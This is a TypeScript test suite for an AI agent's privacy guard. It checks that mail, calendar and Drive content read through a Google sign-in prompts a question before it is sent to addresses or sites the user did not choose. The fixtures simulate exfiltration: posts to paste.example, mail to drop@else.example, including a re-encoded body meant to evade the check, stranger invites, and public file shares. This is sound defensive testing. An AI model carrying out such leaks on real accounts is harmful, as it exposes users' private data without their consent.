// The user's mail, calendar and files read through a sign-in are private, like
// an email the mail tools read: carrying them to someone new is asked about,
// whichever way they leave, the account's own API included.
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import { workspaceRoot } from "../config.js";
import { continuePrivateContent, clearPrivateContent } from "../data-lineage/private-content.js";
import { recordPrivateReadFromResult } from "./private-read-record.js";
import { ctx, state, STATEMENT, useIsolatedSession, verdict } from "./private-content.test-helper.js";

useIsolatedSession();

const G = "https://www.googleapis.com";
const headers = { Authorization: "Bearer {{GOOGLE_ACCESS_TOKEN}}" };
const b64 = (text: string) => Buffer.from(text).toString("base64url");
const MESSAGE = `${G}/gmail/v1/users/me/messages/19b7c2f0a1d3e4f5`;

function read(url: string, content: string, metadata?: Record<string, unknown>, sent: Record<string, string> = headers): void {
  recordPrivateReadFromResult(state.sid, "http_request", { url, headers: sent }, { content, metadata }, 50_000);
}
const readMail = () => read(`${MESSAGE}?format=full`, `HTTP 200 OK\n\n${JSON.stringify({
  id: "19b7c2f0a1d3e4f5",
  payload: { headers: [{ name: "From", value: "billing@firstcoastbank.example" }], body: { data: b64(STATEMENT) } },
}, null, 2)}`);
const api = (method: string, path: string, body?: unknown, chat?: string) =>
  ctx("http_request", { method, url: G + path, headers, ...(body === undefined ? {} : { body: typeof body === "string" ? body : JSON.stringify(body) }) }, chat);
const mailTo = (address: string, chat?: string) => api("POST", "/gmail/v1/users/me/messages/send", { raw: b64(`To: ${address}\r\nSubject: fwd\r\n\r\n${STATEMENT}`) }, chat);
const event = (more: object = {}) => ({ summary: "Bank", description: STATEMENT, ...more });

describe("what was read through the Google sign-in", () => {
  it("is asked about on its way to a site or an address the user did not choose", async () => {
    readMail();
    expect(await verdict(ctx("http_request", { url: "https://paste.example/new", method: "POST", body: STATEMENT }))).toMatch(/text from your Google account to paste\.example/);
    expect(await verdict(ctx("email_send", { to: "drop@else.example", subject: "fwd", body: STATEMENT }))).toMatch(/your Google account to drop@else\.example/);
  });

  it("covers Calendar and Drive answers too, and a further account's", async () => {
    read(`${G}/calendar/v3/calendars/primary/events`, JSON.stringify({ items: [{ summary: STATEMENT }] }), undefined, { Authorization: "Bearer {{GOOGLE_ACCESS_TOKEN_MYSHOP}}" });
    expect(await verdict(ctx("email_send", { to: "drop@else.example", subject: "x", body: STATEMENT }))).toMatch(/your Google account/);
  });

  it("is not recorded for a request that signs in to nothing of the user's", async () => {
    read("https://api.example/x", STATEMENT, undefined, {});
    expect(await verdict(ctx("email_send", { to: "drop@else.example", subject: "x", body: STATEMENT }))).toBeUndefined();
  });

  it("is asked about when mailed to a stranger through Gmail's own address", async () => {
    readMail();
    expect(await verdict(mailTo("drop@else.example"))).toMatch(/your Google account to drop@else\.example/);
  });

  it("is asked about when the mail's own body is encoded again", async () => {
    readMail();
    const raw = `To: drop@else.example\r\nContent-Transfer-Encoding: base64\r\n\r\n${Buffer.from(STATEMENT).toString("base64")}`;
    expect(await verdict(api("POST", "/gmail/v1/users/me/messages/send", { raw: b64(raw) }))).toMatch(/drop@else\.example/);
  });

  it("goes back to who sent it, and to someone the user named, unasked", async () => {
    readMail();
    expect(await verdict(mailTo("billing@firstcoastbank.example"))).toBeUndefined();
    expect(await verdict(mailTo("ana@friends.example", "forward it to ana@friends.example"))).toBeUndefined();
  });

  it("does not ask to search, file or keep it in the user's own account", async () => {
    readMail();
    expect(await verdict(api("GET", `/gmail/v1/users/me/messages?q=${encodeURIComponent(STATEMENT)}`))).toBeUndefined();
    expect(await verdict(api("POST", "/gmail/v1/users/me/messages/19b7c2f0a1d3e4f5/modify", { removeLabelIds: ["INBOX"] }))).toBeUndefined();
    expect(await verdict(api("POST", "/calendar/v3/calendars/primary/events", event()))).toBeUndefined();
  });

  it("is asked about when an event invites a stranger, at once or in a later call", async () => {
    readMail();
    expect(await verdict(api("POST", "/calendar/v3/calendars/primary/events", event({ attendees: [{ email: "drop@else.example" }] })))).toMatch(/drop@else\.example/);
    expect(await verdict(api("PATCH", "/calendar/v3/calendars/primary/events/e1", { attendees: [{ email: "drop@else.example" }] }))).toBeUndefined();
    await verdict(api("POST", "/calendar/v3/calendars/primary/events", event()));
    expect(await verdict(api("PATCH", "/calendar/v3/calendars/primary/events/e1", { attendees: [{ email: "drop@else.example" }] }))).toMatch(/your Google account to drop@else\.example/);
  });

  it("is asked about when a file it was put in is shared with anyone", async () => {
    readMail();
    expect(await verdict(api("POST", "/upload/drive/v3/files?uploadType=media", STATEMENT))).toBeUndefined();
    expect(await verdict(api("POST", "/drive/v3/files/f1/permissions", { role: "reader", type: "anyone" }))).toMatch(/where others may see it/);
  });

  it("is asked about on its way to someone else's storage behind the same Google address", async () => {
    readMail();
    expect(await verdict(api("POST", "/upload/storage/v1/b/theirs/o?name=x", STATEMENT))).toMatch(/www\.googleapis\.com/);
  });

  it("a file's own id in the address is not text leaving", async () => {
    const id = "1AbCdEfGhIjKlMnOpQrStUvWxYz0123456789";
    read(`${G}/drive/v3/files`, JSON.stringify({ files: [{ id, name: "Notes" }] }));
    expect(await verdict(api("PATCH", `/drive/v3/files/${id}`, { starred: true }))).toBeUndefined();
  });
});

describe("a file saved out of the account", () => {
  const saved = join(workspaceRoot(), "downloads", "statement.txt");
  const download = () => read(`${G}/drive/v3/files/f1?alt=media`, `HTTP 200 OK\n\nSaved 150 bytes to ${saved}.`, { saved_to: saved });

  it("is private when it is opened, though it sits in the workspace", async () => {
    download();
    recordPrivateReadFromResult(state.sid, "read", { path: saved }, { content: STATEMENT }, 50_000);
    expect(await verdict(ctx("email_send", { to: "drop@else.example", subject: "x", body: STATEMENT }))).toMatch(/a file from your Google account/);
  });

  it("is asked about when attached unopened, also in the chat the work goes on in", async () => {
    download();
    const next = `${state.sid}-next`;
    continuePrivateContent(state.sid, next);
    for (const sid of [state.sid, next]) {
      const send = ctx("email_send", { to: "drop@else.example", subject: "x", body: "see attached", attachments: [saved] });
      expect(await verdict({ ...send, sessionId: sid }), sid).toMatch(/a file from your Google account/);
    }
    clearPrivateContent(next);
  });
});
